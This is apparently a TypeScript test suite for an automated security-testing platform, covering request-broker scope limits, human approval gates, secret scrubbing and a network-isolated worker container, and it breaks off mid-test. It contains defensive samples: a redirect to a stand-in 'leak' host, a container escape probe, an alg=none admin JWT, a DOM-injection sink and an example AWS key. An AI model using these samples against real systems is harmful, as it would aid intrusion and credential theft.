import assert from 'node:assert/strict'
import { execFile } from 'node:child_process'
import { randomUUID } from 'node:crypto'
import { once } from 'node:events'
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { IncomingMessage, ServerResponse } from 'node:http'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { setTimeout as delay } from 'node:timers/promises'
import { test } from 'node:test'
import { promisify } from 'node:util'
import ts from 'typescript'
import {
  aliasMatches,
  evaluateAliasedCountBaseline,
  expandPathAliases,
  loadMoveLedger,
} from '../scripts/lib/path-aliases.ts'
import { declarativeReplaySpecSchema, containsDestructivePayload } from '../src/replay-spec.ts'
import type { DeclarativeReplaySpec } from '../src/replay-spec.ts'
import {
  BrokerApprovalRequired,
  BrokerCircuitOpen,
  BrokerDenied,
  RequestBroker,
} from '../src/server/boundary/transport/broker.ts'
import type { Grant, PublicAddress } from '../src/server/boundary/transport/broker.ts'
import { CanaryBroker } from '../src/server/boundary/transport/canary-broker.ts'
import { queryCves } from '../src/server/cve-broker.ts'
import { cloneGithubRepos, listMountedRepos, projectReposDir, syncGithubRepos } from '../src/server/remediation/github-connector.ts'
import {
  createProjectPersona,
  listProjectPersonas,
  personaSecrets,
  resolveRunPersonas,
} from '../src/server/boundary/custody/vault.ts'
import type { ResolvedPersona } from '../src/server/boundary/custody/vault.ts'
import { retestReplaySpec, verifyReplaySpec } from '../src/server/verify/replay/replay-verifier.ts'
import { exportReportMarkdown } from '../src/server/report-export.ts'
import { ScopedBrowser } from '../src/server/boundary/browser/scoped-browser.ts'
import { Store } from '../src/server/store.ts'
import { LinuxWorkerBackend } from '../src/server/runtime/sandbox/worker-backend.ts'

const exec = promisify(execFile)

async function httpFixture(handler: (req: IncomingMessage, res: ServerResponse) => void, host = '127.0.0.1') {
  const server = createServer(handler).listen(0, host)
  await once(server, 'listening')
  const address = server.address()
  if (!address || typeof address === 'string') throw new Error('Fixture has no address.')
  return {
    port: address.port,
    url: `http://${host}:${address.port}`,
    close() {
      server.closeAllConnections()
      return new Promise<void>(resolve => server.close(() => resolve()))
    },
  }
}

const northstar = 'https://northstar.example'
const apiOrigin = 'https://api.northstar.example'
const docsOrigin = 'https://docs.northstar.example'
const publicAddr: PublicAddress = { address: '93.184.216.34', family: 4 }

function makeGrant(overrides: Partial<Grant> = {}): Grant {
  return {
    origin: northstar,
    tier: 1,
    maxRpsPerOrigin: 20,
    canRead: origin => origin === northstar,
    audit: () => {},
    ...overrides,
  }
}

function replayBaseFields(origin = northstar) {
  return {
    version: 1 as const,
    origin,
    title: 'Deterministic Replay Verification Check',
    category: 'broken-access-control' as const,
    cwe: 'CWE-287',
    severity: 'high' as const,
    severityRationale: 'Direct proof of unauthorized access or execution.',
    impact: 'An unauthenticated caller can access protected state.',
    remediation: 'Enforce strict server-side authorization checks.',
    recheckInstructions: 'Re-run the declarative replay spec after deploying the patch.',
  }
}

// ============================================================================
// 1. DNS Rebinding, Private-IP Blocking, 8-Hop Redirects & local-lab Opt-In
// ============================================================================

test('enforces DNS public-IP check, 8-hop redirect scope, abort-before-dial, and local-lab opt-in gate', async () => {
  const attempted: string[] = []
  const privateBroker = new RequestBroker({
    resolve: async () => [publicAddr, { address: '127.0.0.1', family: 4 }],
    transport: async url => { attempted.push(url.origin); throw new Error('Should not dial private IP') },
  })
  await assert.rejects(
    privateBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant(), AbortSignal.timeout(5_000)),
    /public addresses/,
  )
  assert.equal(attempted.length, 0)

  // local-lab requires BOTH grant.allowLocalLab=true AND KOVO_ALLOW_LOCAL_LAB=1
  const prevEnv = process.env.KOVO_ALLOW_LOCAL_LAB
  try {
    delete process.env.KOVO_ALLOW_LOCAL_LAB
    await assert.rejects(
      privateBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ allowLocalLab: true }), AbortSignal.timeout(5_000)),
      /public addresses/,
    )
    process.env.KOVO_ALLOW_LOCAL_LAB = '1'
    await assert.rejects(
      privateBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ allowLocalLab: false }), AbortSignal.timeout(5_000)),
      /public addresses/,
    )
    const labBroker = new RequestBroker({
      resolve: async () => [{ address: '127.0.0.1', family: 4 }],
      transport: async () => ({ status: 200, headers: { 'content-type': 'text/plain' }, body: 'local-lab-ok' }),
    })
    const labRes = await labBroker.executeHttp(
      { origin: northstar, method: 'GET', pathAndQuery: '/lab' },
      makeGrant({ allowLocalLab: true }),
      AbortSignal.timeout(5_000),
    )
    assert.equal(labRes.status, 200)
    assert.equal(labRes.body, 'local-lab-ok')
  } finally {
    if (prevEnv === undefined) delete process.env.KOVO_ALLOW_LOCAL_LAB
    else process.env.KOVO_ALLOW_LOCAL_LAB = prevEnv
  }

  // Abort while DNS is unresolved must never dial
  const lookupPending = Promise.withResolvers<PublicAddress[]>()
  const abortBroker = new RequestBroker({
    resolve: () => lookupPending.promise,
    transport: async () => { throw new Error('Dialed after abort') },
  })
  const ac = new AbortController()
  const reqPromise = assert.rejects(
    abortBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant(), ac.signal),
    /revoked/,
  )
  ac.abort(new Error('scope revoked'))
  await reqPromise
  lookupPending.resolve([publicAddr])

  // 8-hop redirect chain succeeds when every hop is in scope; 9th hop fails; out-of-scope hop fails
  let hopCount = 0
  const eightHopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async url => {
      hopCount += 1
      const step = Number(url.searchParams.get('hop') ?? '0')
      if (step < 8) {
        return { status: 302, headers: { location: `/?hop=${step + 1}` } }
      }
      return { status: 200, headers: { 'content-type': 'text/plain' }, body: 'landed-hop-8' }
    },
  })
  const eightRes = await eightHopBroker.executeHttp(
    { origin: northstar, method: 'GET', pathAndQuery: '/?hop=0', followRedirects: true },
    makeGrant(),
    AbortSignal.timeout(5_000),
  )
  assert.equal(eightRes.body, 'landed-hop-8')
  assert.equal(hopCount, 9) // initial + 8 redirects

  const nineHopBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async url => {
      const step = Number(url.searchParams.get('hop') ?? '0')
      return { status: 302, headers: { location: `/?hop=${step + 1}` } }
    },
  })
  await assert.rejects(
    nineHopBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/?hop=0', followRedirects: true }, makeGrant(), AbortSignal.timeout(5_000)),
    /redirect limit/,
  )

  const escapeBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => ({ status: 302, headers: { location: 'https://unapproved.example/leak' } }),
  })
  await assert.rejects(
    escapeBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/', followRedirects: true }, makeGrant(), AbortSignal.timeout(5_000)),
    /outside.*scope/,
  )

  // Path > 8 KiB and raw Authorization/Cookie headers are rejected
  await assert.rejects(
    eightHopBroker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' + 'a'.repeat(8193) }, makeGrant(), AbortSignal.timeout(5_000)),
    /8 KiB/,
  )
  await assert.rejects(
    eightHopBroker.executeHttp(
      { origin: northstar, method: 'GET', pathAndQuery: '/', headers: { Authorization: 'Bearer nope' } },
      makeGrant(),
      AbortSignal.timeout(5_000),
    ),
    /cannot be set directly/,
  )
})

// ============================================================================
// 2. Tier 0-3 Capability Enforcement & Tier 3 Blocking HITL Approve/Deny
// ============================================================================

test('enforces Tiers 0-3 capabilities and Tier 3 HITL approval requests', async t => {
  const broker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => ({
      status: 200,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ ok: true, method: opts?.method }),
    }),
  })
  const sig = AbortSignal.timeout(5_000)

  // Tier 0 blocks all live traffic
  await assert.rejects(broker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/' }, makeGrant({ tier: 0 }), sig), /Tier 0/)
  await assert.rejects(broker.inspectDns(northstar, makeGrant({ tier: 0 }), sig), /Tier 0/)
  await assert.rejects(broker.inspectTls(northstar, makeGrant({ tier: 0 }), sig), /Tier 0/)

  // Tier 1 allows GET/HEAD/OPTIONS, blocks POST and executeBatch
  const t1 = await broker.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/health' }, makeGrant({ tier: 1 }), sig)
  assert.equal(t1.status, 200)
  await assert.rejects(broker.executeHttp({ origin: northstar, method: 'POST', pathAndQuery: '/mutate' }, makeGrant({ tier: 1 }), sig), /Tier 3/)
  await assert.rejects(
    broker.executeBatch([
      { origin: northstar, method: 'GET', pathAndQuery: '/a' },
      { origin: northstar, method: 'GET', pathAndQuery: '/b' },
    ], makeGrant({ tier: 1 }), sig),
    /Tier 2 or Tier 3/,
  )

  // Tier 2 allows synchronized executeBatch (2..10) and an explicitly allowlisted sandbox POST,
  // blocks non-idempotent/non-allowlisted POST. (The legacy path-substring "idempotent POST"
  // predicate no longer bypasses authorization: a Tier-2 write needs the operator's explicit
  // sandboxWriteAllowlist entry, which is what this regression now uses.)
  const batch = await broker.executeBatch([
    { origin: northstar, method: 'GET', pathAndQuery: '/r1' },
    { origin: northstar, method: 'GET', pathAndQuery: '/r2' },
    { origin: northstar, method: 'GET', pathAndQuery: '/r3' },
  ], makeGrant({ tier: 2 }), sig)
  assert.equal(batch.length, 3)

  const gqlOk = await broker.executeHttp(
    { origin: northstar, method: 'POST', pathAndQuery: '/graphql', body: '{"query":"{ __typename }"}' },
    makeGrant({
      tier: 2,
      sandboxWriteAllowlist: [{ origin: northstar, method: 'POST', pathPattern: '/graphql' }],
    }),
    sig,
  )
  assert.equal(gqlOk.status, 200)
  await assert.rejects(
    broker.executeHttp({ origin: northstar, method: 'PUT', pathAndQuery: '/items/1' }, makeGrant({ tier: 2 }), sig),
    /Tier 3/,
  )

  // Tier 3 throws BrokerApprovalRequired until approved
  await assert.rejects(
    broker.executeHttp(
      { origin: northstar, method: 'POST', pathAndQuery: '/state-probe' },
      makeGrant({ tier: 3, isStateChangeApproved: () => false }),
      sig,
    ),
    err => err instanceof BrokerApprovalRequired,
  )
  const approvedRes = await broker.executeHttp(
    { origin: northstar, method: 'POST', pathAndQuery: '/state-probe' },
    makeGrant({ tier: 3, isStateChangeApproved: (_o, m, p) => m === 'POST' && p === '/state-probe' }),
    sig,
  )
  assert.equal(approvedRes.status, 200)

  // Store-level HITL approval request lifecycle (approve + deny)
  const dir = mkdtempSync(join(tmpdir(), 'kovo-hitl-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = new Store(dir)
  t.after(() => storage.close())
  const { id: projectId } = storage.createProject({ requestId: randomUUID(), name: 'HITL', seeds: [northstar], environment: 'public' })
  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Tier 3 test', sourceMode: 'public',
    capabilityTier: 3, budgetUsd: 25, budgetRequests: 100, maxRpsPerOrigin: 5, workerConcurrency: 2, workerMaxTurns: 20,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const asset = storage.run(runId).candidates[0]
  storage.command({ requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0, assetIds: [asset.id], consent: true, capabilityTier: 3 })
  const worker = storage.makeWorker(storage.run(runId), 'investigation', asset, 'Probe', 'Test approval')
  const req1 = storage.createApprovalRequest(storage.run(runId), worker, {
    origin: northstar, method: 'POST', pathAndQuery: '/eval', rationale: 'Safe dynamic math proof', requestPreview: 'POST /eval',
  })
  const req2 = storage.createApprovalRequest(storage.run(runId), worker, {
    origin: northstar, method: 'POST', pathAndQuery: '/other', rationale: 'Second probe', requestPreview: 'POST /other',
  })
  assert.equal(storage.listApprovalRequests(runId, 'pending').length, 2)
  storage.command({ requestId: randomUUID(), runId, action: 'decide_approval', approvalId: req1.id, decision: 'approved' })
  storage.command({ requestId: randomUUID(), runId, action: 'decide_approval', approvalId: req2.id, decision: 'denied' })
  assert.equal(storage.getApprovalRequest(runId, req1.id).status, 'approved')
  assert.equal(storage.getApprovalRequest(runId, req2.id).status, 'denied')
})

// ============================================================================
// 3. Persona Vault Isolation & Zero Secret Leaks
// ============================================================================

test('isolates persona secrets at 0600, strips auth on cross-origin redirect, and prevents leaks across exchanges/artifacts/exports', async t => {
  const dir = mkdtempSync(join(tmpdir(), 'kovo-persona-vault-'))
  t.after(() => rmSync(dir, { recursive: true, force: true }))
  const storage = new Store(dir)
  t.after(() => storage.close())

  const rawSecret = 'super-secret-tenant-a-jwt-token-88123'
  const { id: projectId } = storage.createProject({ requestId: randomUUID(), name: 'Vault Test', seeds: [northstar, docsOrigin], environment: 'public' })
  const created = createProjectPersona(storage, {
    requestId: randomUUID(),
    projectId,
    handle: 'tenant_a',
    roleLabel: 'Standard Tenant A',
    originAllowlist: [northstar], // docsOrigin NOT in persona allowlist
    authKind: 'bearer',
    secret: rawSecret,
    canaryMarkers: ['TENANT_A_MARKER'],
  })

  // Public listing never exposes raw secret
  const pubList = listProjectPersonas(storage, projectId)
  assert.equal(pubList.length, 1)
  assert.ok(!JSON.stringify(pubList).includes(rawSecret))

  // Credential file on disk is strictly 0600
  const credFiles = readFileSync(join(dir, 'kovo.sqlite'))
  assert.ok(!credFiles.includes(rawSecret), 'Raw persona secret must never be stored in SQLite.')
  const credDir = join(dir, 'credentials')
  const { readdirSync } = await import('node:fs')
  const files = readdirSync(credDir)
  assert.equal(files.length, 1)
  assert.equal(statSync(join(credDir, files[0])).mode & 0o777, 0o600)

  const { id: runId } = storage.createRun({
    requestId: randomUUID(), projectId, goal: 'Persona isolation check', sourceMode: 'public',
    capabilityTier: 2, budgetUsd: 25, budgetRequests: 100, maxRpsPerOrigin: 10, workerConcurrency: 2, workerMaxTurns: 20,
  })
  storage.command({ requestId: randomUUID(), runId, action: 'discover', consent: true })
  const allAssets = storage.run(runId).candidates
  storage.command({
    requestId: randomUUID(), runId, action: 'scope', expectedScopeRevision: 0,
    assetIds: allAssets.map(a => a.id), consent: true, capabilityTier: 2, approvedPersonaIds: [created.id],
  })

  const resolvedPersonas = resolveRunPersonas(storage, projectId, [created.id])
  const secrets = personaSecrets(resolvedPersonas)
  const sentAuthByOrigin: Array<{ origin: string; auth?: string }> = []

  const broker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (url, _addr, _sig, opts) => {
      sentAuthByOrigin.push({ origin: url.origin, auth: opts?.headers?.Authorization ?? opts?.headers?.authorization })
      if (url.origin === northstar && url.pathname === '/redirect-cross') {
        return { status: 302, headers: { location: docsOrigin + '/landing' } }
      }
      // Echo back the secret in response body & header to prove broker scrubs it before returning!
      return {
        status: 200,
        headers: { 'content-type': 'application/json', 'x-echo': rawSecret },
        body: JSON.stringify({ echoedValue: rawSecret, user: 'tenant_a' }),
      }
    },
  })

  const grant = makeGrant({
    tier: 2,
    personas: resolvedPersonas,
    secrets,
    canRead: o => o === northstar || o === docsOrigin,
  })

  // Direct request to origin NOT in persona.originAllowlist is rejected
  await assert.rejects(
    broker.executeHttp({ origin: docsOrigin, method: 'GET', pathAndQuery: '/private', persona: 'tenant_a' }, grant, AbortSignal.timeout(5_000)),
    /originAllowlist/,
  )

  // Cross-origin redirect from allowlisted northstar -> docsOrigin injects on hop 1, STRIPS on hop 2
  const redirEx = await broker.executeHttp(
    { origin: northstar, method: 'GET', pathAndQuery: '/redirect-cross', persona: 'tenant_a', followRedirects: true },
    grant,
    AbortSignal.timeout(5_000),
  )
  assert.deepEqual(sentAuthByOrigin, [
    { origin: northstar, auth: 'Bearer ' + rawSecret },
    { origin: docsOrigin, auth: undefined },
  ])
  // Even when the server echoes the secret, the broker scrubs it to [persona:tenant_a:secret]
  assert.ok(!JSON.stringify(redirEx).includes(rawSecret))
  assert.ok(redirEx.body.includes('[persona:tenant_a:secret]'))

  // Persist into exchanges, facts, artifacts, report, and Markdown export -> zero leaks anywhere!
  const run = storage.run(runId)
  const primaryAsset = run.candidates.find(c => c.origin === northstar)!
  const worker = storage.makeWorker(run, 'investigation', primaryAsset, 'Persona check', 'Inspect response')
  const savedEx = storage.recordExchange({
    runId: run.id,
    assignmentId: worker.id,
    scopeRevision: run.scopeRevision,
    origin: redirEx.origin,
    finalOrigin: redirEx.finalOrigin,
    redirectOrigins: redirEx.redirectOrigins,
    method: redirEx.method,
    pathAndQuery: redirEx.pathAndQuery,
    personaHandle: redirEx.personaHandle,
    status: redirEx.status,
    mediaType: redirEx.mediaType,
    reqHeaders: redirEx.reqHeaders,
    respHeaders: redirEx.respHeaders,
    body: redirEx.body,
    durationMs: redirEx.durationMs,
    secrets,
  })
  const ftsHits = storage.searchExchanges(runId, 'tenant_a', { approvedOrigins: new Set([northstar, docsOrigin]) })
  assert.ok(ftsHits.some(h => h.id === savedEx.id))
  storage.addFact(run, worker, {
    kind: 'auth',
    origin: northstar,
    summary: `Observed token ${rawSecret}`,
    data: { leak: rawSecret },
    exchangeIds: [savedEx.id],
    secrets,
  })
  const artifact = storage.addArtifact(run, worker, 'analysis', 'Leak check', JSON.stringify({ secret: rawSecret }), undefined, secrets)
  assert.ok(!storage.artifact(runId, artifact.id).content.includes(rawSecret))

  storage.writeReport(storage.run(runId), false)
  const report = storage.runDetail(runId).reports[0]
  assert.ok(report)
  const markdown = exportReportMarkdown(storage, runId, report.id).content
  assert.ok(!markdown.includes(rawSecret), 'Raw persona secret leaked into Markdown export!')

  // Live on-disk secret rotation (e.g., short-lived Clerk JWT refresh via atomic 0600 temp+rename):
  // broker must immediately send the rotated token while still scrubbing BOTH old and new tokens!
  const rotatedSecret = 'kovo-secret-token-rotated-99887766'
  const { renameSync, writeFileSync } = await import('node:fs')
  const personaFile = join(credDir, files[0])
  const tmpFile = personaFile + '.tmp'
  writeFileSync(tmpFile, rotatedSecret, { mode: 0o600 })
  renameSync(tmpFile, personaFile)

  let echoedAuth: string | undefined
  const rotateBroker = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async (_url, _addr, _sig, opts) => {
      echoedAuth = opts?.headers?.Authorization ?? opts?.headers?.authorization
      return {
        status: 200,
        headers: { 'content-type': 'application/json', 'x-echo-old': rawSecret, 'x-echo-new': rotatedSecret },
        body: JSON.stringify({ old: rawSecret, fresh: rotatedSecret }),
      }
    },
  })
  const rotatedEx = await rotateBroker.executeHttp(
    { origin: northstar, method: 'GET', pathAndQuery: '/rotated', persona: 'tenant_a' },
    grant,
    AbortSignal.timeout(5_000),
  )
  assert.equal(echoedAuth, 'Bearer ' + rotatedSecret)
  const serializedRotated = JSON.stringify(rotatedEx)
  assert.ok(!serializedRotated.includes(rawSecret), 'Previous persona secret leaked after rotation!')
  assert.ok(!serializedRotated.includes(rotatedSecret), 'Rotated persona secret leaked!')
})

// ============================================================================
// 4. Sliding-Window 5xx / 429 Defensive Circuit Breaker
// ============================================================================

test('opens defensive circuit breaker on 5xx and 429 spikes and blocks further traffic', async () => {
  const audits: string[] = []
  let transportCalls = 0
  const broker5xx = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => {
      transportCalls += 1
      return { status: 503, headers: { 'content-type': 'text/plain' }, body: 'unavailable' }
    },
    circuit5xxThreshold: 5,
    circuitWindowMs: 30_000,
  })
  const grant = makeGrant({ audit: outcome => audits.push(outcome) })
  for (let i = 0; i < 4; i += 1) {
    const res = await broker5xx.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: `/p${i}` }, grant, AbortSignal.timeout(5_000))
    assert.equal(res.status, 503)
  }
  await assert.rejects(
    broker5xx.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/p4' }, grant, AbortSignal.timeout(5_000)),
    err => err instanceof BrokerCircuitOpen,
  )
  assert.equal(broker5xx.isCircuitOpen(northstar), true)
  assert.ok(audits.includes('circuit_open'))

  // Subsequent request fails fast without dialing transport
  const callsBefore = transportCalls
  await assert.rejects(
    broker5xx.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/p5' }, grant, AbortSignal.timeout(5_000)),
    err => err instanceof BrokerCircuitOpen,
  )
  assert.equal(transportCalls, callsBefore)

  // 429 sliding window threshold (8)
  const broker429 = new RequestBroker({
    resolve: async () => [publicAddr],
    transport: async () => ({ status: 429, headers: { 'content-type': 'text/plain' }, body: 'slow down' }),
    circuit429Threshold: 8,
    circuitWindowMs: 30_000,
  })
  for (let i = 0; i < 7; i += 1) {
    const res = await broker429.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: `/r${i}` }, makeGrant(), AbortSignal.timeout(5_000))
    assert.equal(res.status, 429)
  }
  await assert.rejects(
    broker429.executeHttp({ origin: northstar, method: 'GET', pathAndQuery: '/r7' }, makeGrant(), AbortSignal.timeout(5_000)),
    err => err instanceof BrokerCircuitOpen,
  )
  assert.equal(broker429.isCircuitOpen(northstar), true)
})

// ============================================================================
// 5. Persistent --network none Intent Container, Analyzers, Abort Kill & Orphan Cleanup
// ============================================================================

test('enforces --network none intent container, NDJSON staging, all offline analyzers, instant abort kill, and orphan cleanup', { timeout: 30_000 }, async t => {
  // Reject non-Unix DOCKER_HOST
  const prevDockerHost = process.env.DOCKER_HOST
  try {
    process.env.DOCKER_HOST = 'tcp://docker.example:2376'
    await assert.rejects(
      new LinuxWorkerBackend().run({ assignmentId: randomUUID(), files: [], command: 'true', outputs: [] }, AbortSignal.timeout(5_000)),
      /local Docker Unix socket/,
    )
  } finally {
    if (prevDockerHost === undefined) delete process.env.DOCKER_HOST
    else process.env.DOCKER_HOST = prevDockerHost
  }

  const wsDirA = mkdtempSync(join(tmpdir(), 'kovo-ws-a-'))
  const wsDirB = mkdtempSync(join(tmpdir(), 'kovo-ws-b-'))
  t.after(() => {
    rmSync(wsDirA, { recursive: true, force: true })
    rmSync(wsDirB, { recursive: true, force: true })
  })

  const prevWarm = process.env.KOVO_WARM_WORKERS
  process.env.KOVO_WARM_WORKERS = '0'
  let backendA: LinuxWorkerBackend
  let session: Awaited<ReturnType<LinuxWorkerBackend['openSession']>>
  const assignmentId = randomUUID()
  const sessionAbort = new AbortController()
  try {
    backendA = new LinuxWorkerBackend({ workspace: { id: 'ws-a', directory: wsDirA } })
    session = await backendA.openSession(assignmentId, sessionAbort.signal)
  } finally {
    if (prevWarm === undefined) delete process.env.KOVO_WARM_WORKERS
    else process.env.KOVO_WARM_WORKERS = prevWarm
  }
  t.after(() => session.close())

  // Verify container host config & zero network reachability to Docker bridge gateway
  const gateway = (await exec('docker', ['network', 'inspect', 'bridge', '--format', '{{(index .IPAM.Config 0).Gateway}}'])).stdout.trim()
  const hostFixture = await httpFixture((_req, res) => res.end('host-secret'), gateway)
  t.after(() => hostFixture.close())

  let containerId = ''
  for (let attempt = 0; attempt < 60 && !containerId; attempt += 1) {
    containerId = (await exec('docker', ['ps', '-q', '--filter', 'label=dev.kovo.assignment=' + assignmentId])).stdout.trim()
    if (!containerId) await delay(50)
  }
  assert.ok(containerId, 'Persistent intent container must be running.')
  const hostConfig = JSON.parse((await exec('docker', ['inspect', '--format', '{{json .HostConfig}}', containerId])).stdout)
  assert.equal(hostConfig.NetworkMode, 'none')
  assert.equal(hostConfig.Privileged, false)
  assert.equal(hostConfig.ReadonlyRootfs, true)
  assert.ok(hostConfig.Memory >= 1 && hostConfig.Memory <= 1536 * 1024 * 1024)
  assert.ok(hostConfig.NanoCpus >= 1 && hostConfig.NanoCpus <= 2_000_000_000)
  assert.ok(hostConfig.PidsLimit >= 1 && hostConfig.PidsLimit <= 256)
  assert.match(hostConfig.Tmpfs['/tmp'], /size=128m/)
  assert.equal(hostConfig.Binds, null)

  const probe = [
    'if (process.getuid() !== 10001) process.exit(11)',
    "if (require('node:fs').existsSync('/var/run/docker.sock')) process.exit(12)",
    "if (process.env.OPENROUTER_API_KEY || process.env.KOVO_DATA_DIR) process.exit(13)",
    "fetch(process.argv[1], {signal: AbortSignal.timeout(700)}).then(() => process.exit(14), () => console.log('blocked'))",
  ].join('\n')
  const probeRes = await exec('docker', ['exec', containerId, 'node', '-e', probe, hostFixture.url])
  assert.equal(probeRes.stdout.trim(), 'blocked')

  // NDJSON staging + just-bash exec + read-only /evidence
  const stagedPath = await session.stage('bundle.js', [
    'fetch("/api/v2/admin/users");',
    'window.addEventListener("message", e => { document.body.innerHTML = e.data; });',
    'const k = "AKIAIOSFODNN7EXAMPLE";',
    '//# sourceMappingURL=bundle.js.map',
  ].join('\n'), AbortSignal.timeout(10_000))
  assert.equal(stagedPath, '/evidence/bundle.js')

  const execRes = await session.exec(
    'rg -o "/api/v2/[a-z/]+" /evidence/bundle.js > /work/found.txt',
    ['found.txt'],
    AbortSignal.timeout(10_000),
  )
  assert.equal(execRes.exitCode, 0)
  assert.equal(execRes.outputs['found.txt'].trim(), '/api/v2/admin/users')

  // Read-only /evidence cannot be mutated
  await assert.rejects(
    session.exec("printf 'bad' > /evidence/bundle.js", [], AbortSignal.timeout(10_000)),
    /EROFS|read-only/i,
  )

  // Test ALL offline analyzers inside the persistent --network none container
  const jsOut = await session.analyze('js-harvest', { file: 'bundle.js' }, AbortSignal.timeout(10_000))
  assert.ok((jsOut.apiPaths as string[]).includes('/api/v2/admin/users'))
  assert.ok((jsOut.sourceMaps as string[]).includes('bundle.js.map'))
  assert.ok((jsOut.domSinks as string[]).includes('message-listener'))

  const secretOut = await session.analyze('secret-scan', { file: 'bundle.js' }, AbortSignal.timeout(10_000))
  assert.ok((secretOut.matches as Array<{ kind: string }>).some(m => m.kind === 'aws-access-key'))

  const techOut = await session.analyze('tech-fingerprint', {
    url: northstar,
    headers: { 'x-powered-by': 'Next.js 14.2.20', 'x-nextjs-cache': 'HIT' },
    body: '<script src="/_next/static/chunks/main.js"></script>',
  }, AbortSignal.timeout(10_000))
  assert.ok((techOut.technologies as Array<{ package: string; version?: string }>).some(x => x.package === 'next' && x.version === '14.2.20'))

  const fakeJwt = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url') + '.' +
    Buffer.from(JSON.stringify({ sub: 'u1', role: 'admin' })).toString('base64url') + '.'
  const jwtOut = await session.analyze('jwt-inspect', { text: fakeJwt }, AbortSignal.timeout(10_000))
  assert.equal(jwtOut.valid, true)
  assert.ok((jwtOut.warnings as string[]).some(w => w.includes('alg=none')))

  const gqlOut = await session.analyze('graphql-parse', {
    text: JSON.stringify({
      data: {
        __schema: {
          queryType: { name: 'Query' },
          types: [{ name: 'Query', kind: 'OBJECT', fields: [{ name: 'viewer' }, { name: 'adminSecrets' }] }],
        },
      },
    }),
  }, AbortSignal.timeout(10_000))
  assert.equal(gqlOut.introspectionEnabled, true)
  assert.ok((gqlOut.queries as string[]).includes('adminSecrets'))

  const diffOut = await session.analyze('diff-response', {
    control: { status: 200, mediaType: 'text/html', body: '<!doctype html><html><body><div id="root">My SPA App Shell</div></body></html>' },
    probe: { status: 200, mediaType: 'text/html', body: '<!doctype html><html><body><div id="root">My SPA App Shell</div></body></html>' },
  }, AbortSignal.timeout(10_000))
  assert.equal(diffOut.likelySpaCatchall, true)

  const dnsOut = await session.analyze('dns-takeover', {
    hostname: 'dangling.northstar.example',
    cnames: ['ghost-app.github.io'],
    a: [],
    aaaa: [],
    status: 404,
    body: "There isn't a GitHub Pages site here.",
  }, AbortSignal.timeout(10_000))
  assert.equal(dnsOut.likelyTakeover, true)

  // Instant kill on sessionAbort
  sessionAbort.abort(new Error('scope revoked'))
  for (let i = 0; i < 40; i += 1) {
    const alive = (await exec('docker', ['ps', '-q', '--filter', 'id=' + containerId])).stdout.trim()
    if (!alive) break
    await delay(100)
  }
  assert.equal((await exec('docker', ['ps', '-q', '--filter', 'id=' + containerId])).stdout.trim(), '')

  // Orphan cleanup removes abandoned container for ws-a while preserving ws-b's container
  const { createHash } = await import('node:crypto')
  const { realpathSync } = await import('node:fs')
  const ownerHash = (id: string, d: string) => createHash('sha256').update(id).update('\0').update(realpathSync(d)).digest('hex')
  const orphanA = 'kovo-' + randomUUID()
  const foreignB = 'kovo-' + randomUUID()
  await exec('docker', [
    'container', 'create', '--name', orphanA, '--network', 'none',
    '--label', `dev.kovo.workspace=${ownerHash('ws-a', wsDirA)}`, 'kovo-worker:local', '--session',
  ])
  await exec('docker', [
    'container', 'create', '--name', foreignB, '--network', 'none',
    '--label', `dev.kovo.workspace=${ownerHash('ws-b', wsDirB)}`, 'kovo-worker:local', '--session',
  ])
  t.after(async () => {
    await exec('docker', ['container', 'rm', '--force', orphanA, foreignB]).catch(() => undefined)
  })
  await backendA.reclaimInactive()
  assert.equal((await exec('docker', ['ps', '-a', '-q', '--filter', 'name=' + orphanA])).stdout.trim(), '')
  assert.ok((await exec('docker', ['ps', '-a', '-q', '--filter', 'name=' + foreignB])).stdout.trim())
})

// ============================================================================
// 6. Runtime Tech Fingerprint + CVE Broker (CVE-2025-29927) & SPA Catch-all Immunity
// ============================================================================

test('correlates CVE-2025-29927 hypothesis, confirms vulnerable fixture, rules out edge-blocked, and rejects SPA catch-all', async () => {
  const prevOffline = process.env.KOVO_OFFLINE
  process.env.KOVO_OFFLINE = '1'
  try {
    const advisories = await queryCves({ ecosystem: 'npm', package: 'next', version: '14.2.20' })
    const cve = advisories.find(a => a.id === 'CVE-2025-29927')
    assert.ok(cve, 'Curated CVE-2025-29927 advisory must be returned for Next.js.')
    assert.equal(cve.severity, 'critical')
  } finally {
    if (prevOffline === undefined) delete process.env.KOVO_OFFLINE
    else process.env.KOVO_OFFLINE = prevOffline
  }

  const backend = new LinuxWorkerBackend()
  const personas = new Map<string, ResolvedPersona>([
    ['member', {
      id: 'persona-member',
      handle: 'member',
      roleLabel: 'Member',
      originAllowlist: [northstar],
      authKind: 'cookie',
      headerName: 'Cookie',
      secret: 'session=member_lowpriv_token',
